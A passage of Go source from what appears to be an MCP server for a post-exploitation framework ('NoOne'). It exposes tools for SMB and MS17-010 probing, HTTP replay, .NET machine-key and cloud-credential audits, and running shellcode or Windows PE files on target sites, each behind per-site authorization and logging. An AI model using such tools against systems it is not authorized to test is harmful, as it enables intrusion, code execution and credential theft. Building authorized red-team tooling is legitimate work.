						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"smb_probe",
			"Negotiate SMB and inspect dialect, signing, capabilities, and security blob from a target site via the net.recon plugin (requires per-site port:scan authorization).",
			"recon",
			app.ScopePortScan,
			[]string{"net.smb_probe", "mcp.smb_probe"},
			func(ctx context.Context, req *mcp.CallToolRequest, args reconHostPortProbeArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "smb_probe", args.SiteID, strings.TrimSpace(args.Host), app.ScopePortScan); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.ReconSMBProbe(ctx, actor, args.SiteID, recon.HostPortRequest{
					Host:      args.Host,
					Port:      args.Port,
					TimeoutMS: args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"netbios_probe",
			"Query NetBIOS node status for names, workgroup, and MAC address from a target site via the net.recon plugin (requires per-site port:scan authorization).",
			"recon",
			app.ScopePortScan,
			[]string{"net.netbios_probe", "mcp.netbios_probe"},
			func(ctx context.Context, req *mcp.CallToolRequest, args reconHostPortProbeArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "netbios_probe", args.SiteID, strings.TrimSpace(args.Host), app.ScopePortScan); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.ReconNetBIOSProbe(ctx, actor, args.SiteID, recon.HostPortRequest{
					Host:      args.Host,
					Port:      args.Port,
					TimeoutMS: args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"oxid_probe",
			"Resolve DCOM OXID endpoint bindings through the target IRemoteSCMActivator interface via the net.recon plugin (requires per-site port:scan authorization).",
			"recon",
			app.ScopePortScan,
			[]string{"net.oxid_probe", "mcp.oxid_probe"},
			func(ctx context.Context, req *mcp.CallToolRequest, args reconHostPortProbeArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "oxid_probe", args.SiteID, strings.TrimSpace(args.Host), app.ScopePortScan); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.ReconOXIDProbe(ctx, actor, args.SiteID, recon.HostPortRequest{
					Host:      args.Host,
					Port:      args.Port,
					TimeoutMS: args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"ms17_probe",
			"Inspect SMB extended security and named pipe state for MS17-010 exposure from a target site via the net.recon plugin (requires per-site port:scan authorization).",
			"recon",
			app.ScopePortScan,
			[]string{"net.ms17_probe", "mcp.ms17_probe"},
			func(ctx context.Context, req *mcp.CallToolRequest, args reconHostPortProbeArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "ms17_probe", args.SiteID, strings.TrimSpace(args.Host), app.ScopePortScan); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.ReconMS17Probe(ctx, actor, args.SiteID, recon.HostPortRequest{
					Host:      args.Host,
					Port:      args.Port,
					TimeoutMS: args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
	}
}

func (s *Server) procNetTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"inspect_process_ports",
			"Collect running processes and listening/active network ports correlated by PID (sys.proc_net plugin; denied by default unless proc:read is authorized for this site in NoOne Desktop).",
			"proc_net",
			app.ScopeProcNet,
			[]string{"sys.proc_net", "mcp.inspect_process_ports"},
			func(ctx context.Context, req *mcp.CallToolRequest, args inspectProcessPortsArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "inspect_process_ports", args.SiteID, strings.TrimSpace(args.Mode), app.ScopeProcNet); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.CollectProcNet(ctx, actor, args.SiteID, procnet.SnapshotRequest{
					Mode:      args.Mode,
					TimeoutMS: args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
	}
}

func (s *Server) httpRepeaterTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"send_http_request",
			"Send and replay an HTTP/HTTPS request from a target site (net.http_repeater plugin; denied by default unless http:send is authorized for this site in NoOne Desktop).",
			"http_repeater",
			app.ScopeHTTPRepeater,
			[]string{"net.http_repeater", "mcp.send_http_request"},
			func(ctx context.Context, req *mcp.CallToolRequest, args sendHTTPRequestArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "send_http_request", args.SiteID, strings.TrimSpace(args.URL), app.ScopeHTTPRepeater); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.SendHTTPRequest(ctx, actor, args.SiteID, resolveMCPHTTPRepeaterRequest(args))
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
	}
}

type listJavaComponentsArgs struct {
	SiteID         string   `json:"site_id" jsonschema:"Target Java site ID (requires per-site container:read authorization)"`
	ContextPath    string   `json:"context_path,omitempty" jsonschema:"Optional context path filter (e.g. '/' or '/app'); empty lists all contexts"`
	SuspiciousOnly bool     `json:"suspicious_only,omitempty" jsonschema:"When true, return only components flagged as suspicious"`
	Types          []string `json:"types,omitempty" jsonschema:"Optional list of component types to include (e.g. filter, servlet, listener, controller, agent, transformer)"`
	Query          string   `json:"query,omitempty" jsonschema:"Optional case-insensitive substring filter across component name, class, path, loader, and metadata"`
}

func filterJavaContainerSnapshot(resp *javacontainer.SnapshotResponse, suspiciousOnly bool, typeSet map[string]bool, query string) *javacontainer.SnapshotResponse {
	if resp == nil || (!suspiciousOnly && len(typeSet) == 0 && query == "") {
		return resp
	}
	q := strings.ToLower(strings.TrimSpace(query))
	filtered := make([]javacontainer.ComponentEntry, 0, len(resp.Components))
	suspiciousCount := 0
	for _, comp := range resp.Components {
		if suspiciousOnly && !comp.Suspicious {
			continue
		}
		if len(typeSet) > 0 && !typeSet[strings.ToLower(strings.TrimSpace(comp.Type))] {
			continue
		}
		if q != "" && !javaComponentMatchesQuery(comp, q) {
			continue
		}
		filtered = append(filtered, comp)
		if comp.Suspicious {
			suspiciousCount++
		}
	}
	copied := *resp
	copied.Components = filtered
	copied.Summary.TotalCount = len(filtered)
	copied.Summary.SuspiciousCount = suspiciousCount
	return &copied
}

func javaComponentMatchesQuery(comp javacontainer.ComponentEntry, lowerQuery string) bool {
	fields := []string{
		comp.Name,
		comp.ClassName,
		comp.InstanceClass,
		comp.Type,
		comp.ContextPath,
		comp.Scope,
		comp.ClassLoader,
		comp.CodeSource,
		comp.ClassSHA256,
	}
	for _, f := range fields {
		if strings.Contains(strings.ToLower(f), lowerQuery) {
			return true
		}
	}
	for _, list := range [][]string{comp.URLPatterns, comp.ServletNames, comp.AnomalyReasons, comp.Interfaces} {
		for _, item := range list {
			if strings.Contains(strings.ToLower(item), lowerQuery) {
				return true
			}
		}
	}
	return false
}

type removeJavaComponentArgs struct {
	SiteID             string   `json:"site_id" jsonschema:"Target Java site ID (requires per-site container:manage authorization)"`
	Type               string   `json:"type" jsonschema:"Component type: servlet, filter, listener, valve, customizer, websocket, interceptor, controller, webflux_filter, webflux_handler_method, webflux_handler_function, netty_handler, agent, or transformer"`
	ContextPath        string   `json:"context_path" jsonschema:"Context path (e.g. '/' or '/app')"`
	Scope              string   `json:"scope,omitempty" jsonschema:"Optional pipeline scope: context, host, engine, connector, pipeline, application, or jvm"`
	Name               string   `json:"name,omitempty" jsonschema:"Component name (required for servlet and filter)"`
	ClassName          string   `json:"class_name,omitempty" jsonschema:"Fully qualified component class name"`
	RetransformClasses []string `json:"retransform_classes,omitempty" jsonschema:"Optional class FQCNs to retransform after removing a transformer component"`
	Force              bool     `json:"force,omitempty" jsonschema:"Force removal even when the component is serving the active NoOne session (warning: disconnects the endpoint)"`
}

func (s *Server) javaContainerTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"list_java_components",
			"List active Java web container and framework components (Servlets, Filters, Listeners, Valves, Jetty Customizers, WebSockets, Spring MVC Interceptors/Controllers, Spring WebFlux WebFilters/Handlers, Netty Handlers, JVM Agents, and ClassFileTransformers) via the split java.container plugin (requires container:read authorization).",
			"java_container",
			app.ScopeJavaContainerRead,
			[]string{"java.container.list", "mcp.list_java_components"},
			func(ctx context.Context, req *mcp.CallToolRequest, args listJavaComponentsArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "list_java_components", args.SiteID, strings.TrimSpace(args.ContextPath), app.ScopeJavaContainerRead); denied != nil {
					return denied, nil, nil
				}
				var typeSet map[string]bool
				if len(args.Types) > 0 {
					supported := make(map[string]bool, len(javacontainer.SupportedComponentTypes))
					for _, st := range javacontainer.SupportedComponentTypes {
						supported[st] = true
					}
					typeSet = make(map[string]bool, len(args.Types))
					for _, rawType := range args.Types {
						norm := strings.ToLower(strings.TrimSpace(rawType))
						if norm == "" {
							continue
						}
						if !supported[norm] {
							return errToolResult(&javacontainer.Error{
								Code:    "invalid_type",
								Message: fmt.Sprintf("unsupported component type %q", rawType),
							}), nil, nil
						}
						typeSet[norm] = true
					}
				}
				resp, err := s.app.InspectJavaContainer(ctx, actor, args.SiteID, javacontainer.InspectRequest{
					ContextPath: args.ContextPath,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(filterJavaContainerSnapshot(resp, args.SuspiciousOnly, typeSet, strings.TrimSpace(args.Query))), nil
			},
		),
		newToolSpec(
			"remove_java_component",
			"Unregister and remove a live Java container or framework component (Servlet, Filter, Listener, non-basic Valve, Jetty Customizer, WebSocket, Spring MVC Interceptor/Controller, Spring WebFlux WebFilter/Handler, Netty Handler, Instrumentation Agent, or ClassFileTransformer) via the split java.container plugin (requires container:manage authorization).",
			"java_container",
			app.ScopeJavaContainerWrite,
			[]string{"java.container.remove", "mcp.remove_java_component"},
			func(ctx context.Context, req *mcp.CallToolRequest, args removeJavaComponentArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				target := strings.TrimSpace(args.Type) + ":" + strings.TrimSpace(args.ContextPath) + ":" + strings.TrimSpace(args.Name+args.ClassName)
				if _, denied := s.authorizePluginTool(ctx, actor, "remove_java_component", args.SiteID, target, app.ScopeJavaContainerWrite); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.RemoveJavaComponent(ctx, actor, args.SiteID, javacontainer.RemoveRequest{
					Type:               args.Type,
					ContextPath:        args.ContextPath,
					Scope:              args.Scope,
					Name:               args.Name,
					ClassName:          args.ClassName,
					RetransformClasses: args.RetransformClasses,
					Force:              args.Force,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
	}
}

type listDotNetComponentsArgs struct {
	SiteID          string `json:"site_id" jsonschema:"Target .NET site ID (requires per-site container:read authorization)"`
	ApplicationPath string `json:"application_path,omitempty" jsonschema:"Optional application path filter (defaults to '/')"`
	ContainerType   string `json:"container_type,omitempty" jsonschema:"Optional detected host filter: iis_aspnet, aspnet_core, or unknown"`
}

type removeDotNetComponentArgs struct {
	SiteID          string `json:"site_id" jsonschema:"Target .NET site ID (requires per-site container:manage authorization)"`
	Type            string `json:"type" jsonschema:"Component type: http_module, http_handler, http_handler_factory, mvc_route, mvc_controller, mvc_action, mvc_filter, virtual_path_provider, middleware, endpoint, or startup_filter"`
	ApplicationPath string `json:"application_path" jsonschema:"Application path (e.g. '/' or '/app')"`
	Scope           string `json:"scope,omitempty" jsonschema:"Optional component scope such as application, host, pipeline, module, handler, route, controller, filter, middleware, endpoint, startup, or provider"`
	Name            string `json:"name,omitempty" jsonschema:"Component name locator"`
	ClassName       string `json:"class_name,omitempty" jsonschema:"Component class name locator"`
	URLPattern      string `json:"url_pattern,omitempty" jsonschema:"URL pattern locator"`
	RoutePattern    string `json:"route_pattern,omitempty" jsonschema:"Route pattern locator"`
	Force           bool   `json:"force,omitempty" jsonschema:"Force removal when the component serves the active NoOne connector session (warning: disconnects the endpoint)"`
}

func (s *Server) dotnetContainerTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"list_dotnet_components",
			"List active IIS / ASP.NET Framework and ASP.NET Core components through the split dotnet.container plugin (requires container:read authorization).",
			"dotnet_container",
			app.ScopeContainerRead,
			[]string{"dotnet.container.list", "mcp.list_dotnet_components"},
			func(ctx context.Context, req *mcp.CallToolRequest, args listDotNetComponentsArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "list_dotnet_components", args.SiteID, strings.TrimSpace(args.ApplicationPath), app.ScopeContainerRead); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.InspectDotNetContainer(ctx, actor, args.SiteID, dotnetcontainer.InspectRequest{
					ApplicationPath: args.ApplicationPath,
					ContainerType:   args.ContainerType,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"remove_dotnet_component",
			"Remove or disable a mutable runtime .NET container component through the split dotnet.container plugin (requires container:manage authorization).",
			"dotnet_container",
			app.ScopeContainerManage,
			[]string{"dotnet.container.remove", "mcp.remove_dotnet_component"},
			func(ctx context.Context, req *mcp.CallToolRequest, args removeDotNetComponentArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				target := strings.TrimSpace(args.Type) + ":" + strings.TrimSpace(args.ApplicationPath) + ":" + strings.TrimSpace(args.Name+args.ClassName+args.RoutePattern+args.URLPattern)
				if _, denied := s.authorizePluginTool(ctx, actor, "remove_dotnet_component", args.SiteID, target, app.ScopeContainerManage); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.RemoveDotNetComponent(ctx, actor, args.SiteID, dotnetcontainer.RemoveRequest{
					Type:            args.Type,
					ApplicationPath: args.ApplicationPath,
					Scope:           args.Scope,
					Name:            args.Name,
					ClassName:       args.ClassName,
					URLPattern:      args.URLPattern,
					RoutePattern:    args.RoutePattern,
					Force:           args.Force,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
	}
}

type auditDotNetConfigArgs struct {
	SiteID       string `json:"site_id" jsonschema:"Target .NET site ID (requires per-site plugin:manage authorization)"`
	Action       string `json:"action,omitempty" jsonschema:"Audit dimension: audit (default), aspnetcore_config, protected_config, machine_key, data_protection, iis_config, or cloud_k8s"`
	AppPath      string `json:"app_path,omitempty" jsonschema:"Optional IIS virtual application path for web.config resolution"`
	ConfigPath   string `json:"config_path,omitempty" jsonschema:"Optional physical web.config or applicationHost.config path (checked against allowed_roots)"`
	IncludeCloud *bool  `json:"include_cloud,omitempty" jsonschema:"Include cloud IMDS and Kubernetes ServiceAccount probes when action is audit (default true)"`
	TimeoutMS    uint32 `json:"timeout_ms,omitempty" jsonschema:"Execution timeout in milliseconds (1000-30000, default 10000)"`
}

func (s *Server) dotNetConfigAuditTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"audit_dotnet_config",
			"Run pure-managed .NET configuration, ProtectedConfigurationSection, machineKey, IDataProtection KeyRing, IIS APP_POOL_CONFIG, and cloud IMDS/Kubernetes posture audit on a .NET target site (dotnet.config_audit). Requires per-site plugin:manage authorization.",
			"dotnet_config_audit",
			app.ScopePluginManage,
			[]string{"plugin.exec", "mcp.audit_dotnet_config"},
			func(ctx context.Context, req *mcp.CallToolRequest, args auditDotNetConfigArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				configPath := strings.TrimSpace(args.ConfigPath)
				roots, denied := s.authorizePluginTool(ctx, actor, "audit_dotnet_config", args.SiteID, configPath, app.ScopePluginManage)
				if denied != nil {
					return denied, nil, nil
				}
				site, err := s.app.GetSite(ctx, args.SiteID)
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				if !strings.EqualFold(site.Runtime, "dotnet") {
					return errToolResult(&javaexec.Error{
						Code:    "unsupported_runtime",
						Message: fmt.Sprintf("dotnet.config_audit is only available for dotnet sites (got %q)", site.Runtime),
					}), nil, nil
				}
				rawArgs := map[string]string{}
				if act := strings.TrimSpace(args.Action); act != "" {
					rawArgs["action"] = act
				}
				if appPath := strings.TrimSpace(args.AppPath); appPath != "" {
					rawArgs["app_path"] = appPath
				}
				if configPath != "" {
					rawArgs["config_path"] = configPath
				}
				if args.IncludeCloud != nil {
					if *args.IncludeCloud {
						rawArgs["include_cloud"] = "1"
					} else {
						rawArgs["include_cloud"] = "0"
					}
				}
				if args.TimeoutMS > 0 {
					rawArgs["timeout_ms"] = strconv.FormatUint(uint64(args.TimeoutMS), 10)
				}
				effectiveArgs, deniedPath, pathErr := enforceBuiltinPluginAllowedRoots(assets.PluginIDDotNetConfigAudit, rawArgs, roots)
				if pathErr != nil {
					return s.denyBuiltinPluginPath(ctx, actor, "audit_dotnet_config", args.SiteID, app.ScopePluginManage, assets.PluginIDDotNetConfigAudit, deniedPath, pathErr), nil, nil
				}
				resp, err := s.app.ExecBuiltinPlugin(ctx, actor, args.SiteID, assets.PluginIDDotNetConfigAudit, effectiveArgs, args.TimeoutMS)
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
	}
}

type inspectDotNetNativeArgs struct {
	SiteID       string `json:"site_id" jsonschema:"Target .NET site ID (requires codeexec:read authorization)"`
	StagingPath  string `json:"staging_path,omitempty" jsonschema:"Optional target directory path to inspect for writability and Linux noexec mount flag (checked against allowed_roots)"`
	VerifyHelper bool   `json:"verify_helper,omitempty" jsonschema:"When true, stage and run the platform native helper probe"`
}

type executeDotNetNativeShellcodeArgs struct {
	SiteID       string `json:"site_id" jsonschema:"Target .NET site ID (requires native:execute authorization)"`
	PayloadB64   string `json:"payload_b64,omitempty" jsonschema:"Base64 shellcode bytes (max 256 KiB inline)"`
	PayloadHex   string `json:"payload_hex,omitempty" jsonschema:"Hex shellcode bytes (max 256 KiB inline)"`
	PayloadPath  string `json:"payload_path,omitempty" jsonschema:"Target filesystem shellcode path (max 16 MiB, checked against allowed_roots)"`
	DeclaredOS   string `json:"declared_os" jsonschema:"Declared payload OS: linux, darwin, or windows"`
	DeclaredArch string `json:"declared_arch" jsonschema:"Declared payload arch: x86_64, aarch64, or x86"`
	DeclaredBits string `json:"declared_bits" jsonschema:"Declared payload bitness: 64 or 32"`
	EntryOffset  int    `json:"entry_offset,omitempty" jsonschema:"Entry offset within payload"`
	ArgText      string `json:"arg_text,omitempty" jsonschema:"Optional argument text passed to shellcode"`
	StagingPath  string `json:"staging_path,omitempty" jsonschema:"Optional writable non-noexec staging directory (checked against allowed_roots)"`
	TimeoutMS    uint32 `json:"timeout_ms,omitempty" jsonschema:"Timeout in milliseconds (default 10000, max 60000)"`
}

type executeDotNetNativePEArgs struct {
	SiteID      string `json:"site_id" jsonschema:"Target .NET site ID (requires native:execute authorization)"`
	PayloadB64  string `json:"payload_b64,omitempty" jsonschema:"Base64 Windows PE (.exe/.dll) bytes (max 256 KiB inline)"`
	PayloadHex  string `json:"payload_hex,omitempty" jsonschema:"Hex Windows PE bytes (max 256 KiB inline)"`
	PayloadPath string `json:"payload_path,omitempty" jsonschema:"Target filesystem PE path (max 16 MiB, checked against allowed_roots)"`
	ExportName  string `json:"export_name,omitempty" jsonschema:"Optional DLL export function name to invoke after DllMain"`
	ArgText     string `json:"arg_text,omitempty" jsonschema:"Optional compatibility argument text (not forwarded by Helper v1 PE mode)"`
	StagingPath string `json:"staging_path,omitempty" jsonschema:"Optional writable non-noexec staging directory (checked against allowed_roots)"`
	TimeoutMS   uint32 `json:"timeout_ms,omitempty" jsonschema:"Timeout in milliseconds (default 10000, max 60000)"`
}

func (s *Server) dotNetNativeTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"inspect_dotnet_native",
			"Probe a .NET target host for native helper OS/architecture, staging directory writability, Linux noexec mount status, and optional helper binary verification. Requires codeexec:read authorization.",
			"dotnet_native",
			app.ScopeCodeExecRead,
			[]string{"dotnet.native.probe", "mcp.inspect_dotnet_native"},
			func(ctx context.Context, req *mcp.CallToolRequest, args inspectDotNetNativeArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				staging := strings.TrimSpace(args.StagingPath)
				allowedRoots, denied := s.authorizePluginTool(ctx, actor, "inspect_dotnet_native", args.SiteID, staging, app.ScopeCodeExecRead)
				if denied != nil {
					return denied, nil, nil
				}
				if staging != "" && len(allowedRoots) > 0 {
					if err := checkJavaExecMCPAllowedRoots(staging, allowedRoots); err != nil {
						s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.inspect_dotnet_native", args.SiteID, staging, "path_not_allowed", &store.ActivityDetails{
							Summary:    "MCP .NET native staging_path denied outside allowed_roots",
							TargetPath: staging,
							Params:     map[string]any{"staging_path": staging},
							AuthScope:  &store.ActivityAuthScope{RequiredScope: app.ScopeCodeExecRead, AllowedRoots: allowedRoots},
							Result:     map[string]any{"error_code": "path_not_allowed", "error_message": err.Error()},
						})
						return errToolResult(err), nil, nil
					}
				}
				resp, err := s.app.ProbeDotNetNative(ctx, actor, args.SiteID, app.DotNetNativeProbeInput{
					StagingPath:  staging,
					VerifyHelper: args.VerifyHelper,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"execute_dotnet_native_shellcode",
			"Execute platform-matched shellcode via the isolated 6-platform native helper process on a .NET target site. Requires native:execute authorization.",
			"dotnet_native",
			app.ScopeNativeExecute,
			[]string{"dotnet.native.payload", "mcp.execute_dotnet_native_shellcode"},
			func(ctx context.Context, req *mcp.CallToolRequest, args executeDotNetNativeShellcodeArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				payloadPath := strings.TrimSpace(args.PayloadPath)
				stagingPath := strings.TrimSpace(args.StagingPath)
				allowedRoots, denied := s.authorizePluginTool(ctx, actor, "execute_dotnet_native_shellcode", args.SiteID, payloadPath, app.ScopeNativeExecute)
				if denied != nil {
					return denied, nil, nil
				}
				for _, p := range []struct{ key, val string }{{"payload_path", payloadPath}, {"staging_path", stagingPath}} {
					if p.val != "" && len(allowedRoots) > 0 {
						if err := checkJavaExecMCPAllowedRoots(p.val, allowedRoots); err != nil {
							s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.execute_dotnet_native_shellcode", args.SiteID, p.val, "path_not_allowed", &store.ActivityDetails{
								Summary:    "MCP .NET shellcode " + p.key + " denied outside allowed_roots",
								TargetPath: p.val,
								Params:     map[string]any{p.key: p.val},
								AuthScope:  &store.ActivityAuthScope{RequiredScope: app.ScopeNativeExecute, AllowedRoots: allowedRoots},
								Result:     map[string]any{"error_code": "path_not_allowed", "error_message": err.Error()},
								HighRisk:   true,
							})
							return errToolResult(err), nil, nil
						}
					}
				}
				resp, err := s.app.ExecuteDotNetNativeShellcode(ctx, actor, args.SiteID, app.DotNetNativeShellcodeInput{
					PayloadB64:   args.PayloadB64,
					PayloadHex:   args.PayloadHex,
					PayloadPath:  payloadPath,
					DeclaredOS:   args.DeclaredOS,
					DeclaredArch: args.DeclaredArch,
					DeclaredBits: args.DeclaredBits,
					EntryOffset:  args.EntryOffset,
					ArgText:      args.ArgText,
					StagingPath:  stagingPath,
					TimeoutMS:    args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"execute_dotnet_native_pe",
			"Execute a Windows x86/x64 PE (.exe or .dll with optional export) inside the isolated Windows native helper process on a .NET target site. Requires native:execute authorization.",
			"dotnet_native",
			app.ScopeNativeExecute,
			[]string{"dotnet.native.payload", "mcp.execute_dotnet_native_pe"},
			func(ctx context.Context, req *mcp.CallToolRequest, args executeDotNetNativePEArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				payloadPath := strings.TrimSpace(args.PayloadPath)
				stagingPath := strings.TrimSpace(args.StagingPath)
				allowedRoots, denied := s.authorizePluginTool(ctx, actor, "execute_dotnet_native_pe", args.SiteID, payloadPath, app.ScopeNativeExecute)
				if denied != nil {
					return denied, nil, nil
				}
				for _, p := range []struct{ key, val string }{{"payload_path", payloadPath}, {"staging_path", stagingPath}} {
					if p.val != "" && len(allowedRoots) > 0 {
						if err := checkJavaExecMCPAllowedRoots(p.val, allowedRoots); err != nil {
							s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.execute_dotnet_native_pe", args.SiteID, p.val, "path_not_allowed", &store.ActivityDetails{
								Summary:    "MCP .NET PE " + p.key + " denied outside allowed_roots",
								TargetPath: p.val,
								Params:     map[string]any{p.key: p.val},
								AuthScope:  &store.ActivityAuthScope{RequiredScope: app.ScopeNativeExecute, AllowedRoots: allowedRoots},
								Result:     map[string]any{"error_code": "path_not_allowed", "error_message": err.Error()},
								HighRisk:   true,
							})
							return errToolResult(err), nil, nil
						}
					}
				}
				resp, err := s.app.ExecuteDotNetNativePE(ctx, actor, args.SiteID, app.DotNetNativePEInput{
					PayloadB64:  args.PayloadB64,
					PayloadHex:  args.PayloadHex,
					PayloadPath: payloadPath,
					ExportName:  args.ExportName,
					ArgText:     args.ArgText,
					StagingPath: stagingPath,
					TimeoutMS:   args.TimeoutMS,
				})
				if err != nil {
					if errors.Is(err, store.ErrNotFound) {
						return errToolResult(app.ErrAccessDenied), nil, nil
					}
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
	}
}

type inspectJavaCodeExecArgs struct {
	SiteID           string `json:"site_id" jsonschema:"Target Java site ID (requires codeexec:read authorization)"`
	Action           string `json:"action,omitempty" jsonschema:"Action: probe (default), jar_list, jar_classes, jar_describe, or native_probe"`
	StagingPath      string `json:"staging_path,omitempty" jsonschema:"Optional target directory path to inspect for writability and Linux noexec mount flag"`
	VerifyHelper     bool   `json:"verify_helper,omitempty" jsonschema:"When action is native_probe, stage and run the platform helper probe"`
	JarID            string `json:"jar_id,omitempty" jsonschema:"JAR handle ID for jar_classes or jar_describe"`
	Offset           int    `json:"offset,omitempty" jsonschema:"Pagination offset for jar_classes"`
	Limit            int    `json:"limit,omitempty" jsonschema:"Pagination limit for jar_classes (max 500)"`
	Query            string `json:"query,omitempty" jsonschema:"Optional substring filter for jar_classes"`
	IncludeResources bool   `json:"include_resources,omitempty" jsonschema:"Include resource entries in jar_classes"`
	ClassName        string `json:"class_name,omitempty" jsonschema:"Class name for jar_describe"`
	ResourceName     string `json:"resource_name,omitempty" jsonschema:"Resource name for jar_describe"`
}

type runJavaBytecodeArgs struct {
	SiteID            string               `json:"site_id" jsonschema:"Target Java site ID (requires codeexec:manage authorization)"`
